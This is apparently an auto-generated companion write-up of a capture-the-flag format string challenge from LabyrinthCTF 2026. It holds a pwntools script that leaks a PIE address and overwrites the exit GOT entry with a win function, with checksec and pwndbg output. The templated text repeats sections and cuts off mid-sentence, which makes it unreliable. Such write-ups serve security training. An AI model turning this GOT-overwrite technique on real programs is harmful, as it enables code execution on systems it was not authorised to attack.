# 23. Strange Encounter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D05EAD788F024D07`
> Repository: Cryptonite-MIT/LabyrinthCTF-2026
> Original path: 23_Strange_Encounter/README.md
> Source: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/23_Strange_Encounter/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** LabyrinthCTF 2026
**Difficulty:** 

## Description

Finally you manage to find your way into the last hallway of the 2nd layer. In front of you is the door that leads to the 3rd layer. But between you and the door, there seems to stand the Minotaur??? How could it possibly have made it this far?

## Concept

Finally you manage to find your way into the last hallway of the 2nd layer. In front of you is the door that leads to the 3rd layer. But between you and the door, there seems to stand the Minotaur??? How could it possibly have made it this far?

## Objective

Reproduce the documented solution for 23. Strange Encounter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Solve (command 2)

## Tools

pwntools, gdb, checksec, strings

## Phases

### exploitation: Solve

This is a simple format strings challenge. The final goal of the challenge is to get a pie leak, and then overwrite a GOT entry with the win function address. For alot of people, this will probably be your first time encountering this kind of challenge so I'll do my best to explain. First, we always start by running checksec on the binary: We can see that we have all the normal binary protections but we only have partial RELRO. I won't attempt to explain all of the protections but I will explain

```bash
pwndbg> got
Filtering out read-only entries (display them with -r or --show-readonly)

State of the GOT of /home/chhayank/Projects/ChallengeMaking/labyrinthCTF/23_strange_encounter/public/handout/vuln_patched:
GOT protection: Partial RELRO | Found 7 GOT entries passing the filter
[0x555555558018] puts@GLIBC_2.2.5 -> 0x7ffff7c80e10 (puts) ◂— endbr64
[0x555555558020] __stack_chk_fail@GLIBC_2.4 -> 0x555555555040 ◂— endbr64
[0x555555558028] setbuf@GLIBC_2.2.5 -> 0x7ffff7c87fa0 (setbuf) ◂— endbr64
[0x555555558030] system@GLIBC_2.2.5 -> 0x555555555060 ◂— endbr64
[0x555555558038] printf@GLIBC_2.2.5 -> 0x7ffff7c606f0 (printf) ◂— endbr64
[0x555555558040] __isoc99_scanf@GLIBC_2.7 -> 0x7ffff7c62090 (__isoc99_scanf) ◂— endbr64
[0x555555558048] exit@GLIBC_2.2.5 -> 0x555555555090 ◂— endbr64
```

**Expected:** ❯ checksec vuln_patched
[*] '/home/chhayank/Projects/ChallengeMaking/labyrinthCTF/23_strange_encounter/public/handout/vuln_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
...
Before you meet your demise, tell me your name: aaaaaaaa%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.
aaaaaaaa0x7ffff7e1ab23.(nil).0x7ffff7d14932.(nil)
0x8.(nil).0x3c.(nil).0x7fffffffcac0.0x6161616161616161.0x70252e70252e7025.0x70252e.

### exploitation: Solve (command 2)

This is a simple format strings challenge. The final goal of the challenge is to get a pie leak, and then overwrite a GOT entry with the win function address. For alot of people, this will probably be your first time encountering this kind of challenge so I'll do my best to explain. First, we always start by running checksec on the binary: We can see that we have all the normal binary protections but we only have partial RELRO. I won't attempt to explain all of the protections but I will explain

```py
from pwn import *

p = process('./vuln_patched')
#p = remote('', 1337, ssl=True)

context.encoding = 'ASCII'
context.arch = 'amd64'

p.recvuntil('name: ')
p.sendline(b'%27$p')
leak = int(p.recvuntil('\n', drop=True), 16)
print(hex(leak))
exitgot = leak+0x2DEF
print(hex(exitgot))
win = leak-0x50
print(hex(win))
pl = fmtstr_payload(10, {exitgot: win}, write_size='short')
print(pl)
p.sendline(pl)
p.interactive()
```

**Expected:** ❯ checksec vuln_patched
[*] '/home/chhayank/Projects/ChallengeMaking/labyrinthCTF/23_strange_encounter/public/handout/vuln_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
...
Before you meet your demise, tell me your name: aaaaaaaa%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.
aaaaaaaa0x7ffff7e1ab23.(nil).0x7ffff7d14932.(nil)
0x8.(nil).0x3c.(nil).0x7fffffffcac0.0x6161616161616161.0x70252e70252e7025.0x70252e.

## Source

- Repository: `Cryptonite-MIT/LabyrinthCTF-2026`
- Path: `23_Strange_Encounter/README.md`
- Commit: `0eb9e29e23806224cfb92a1fe439726b29a17ce6`
- URL: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/23_Strange_Encounter/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
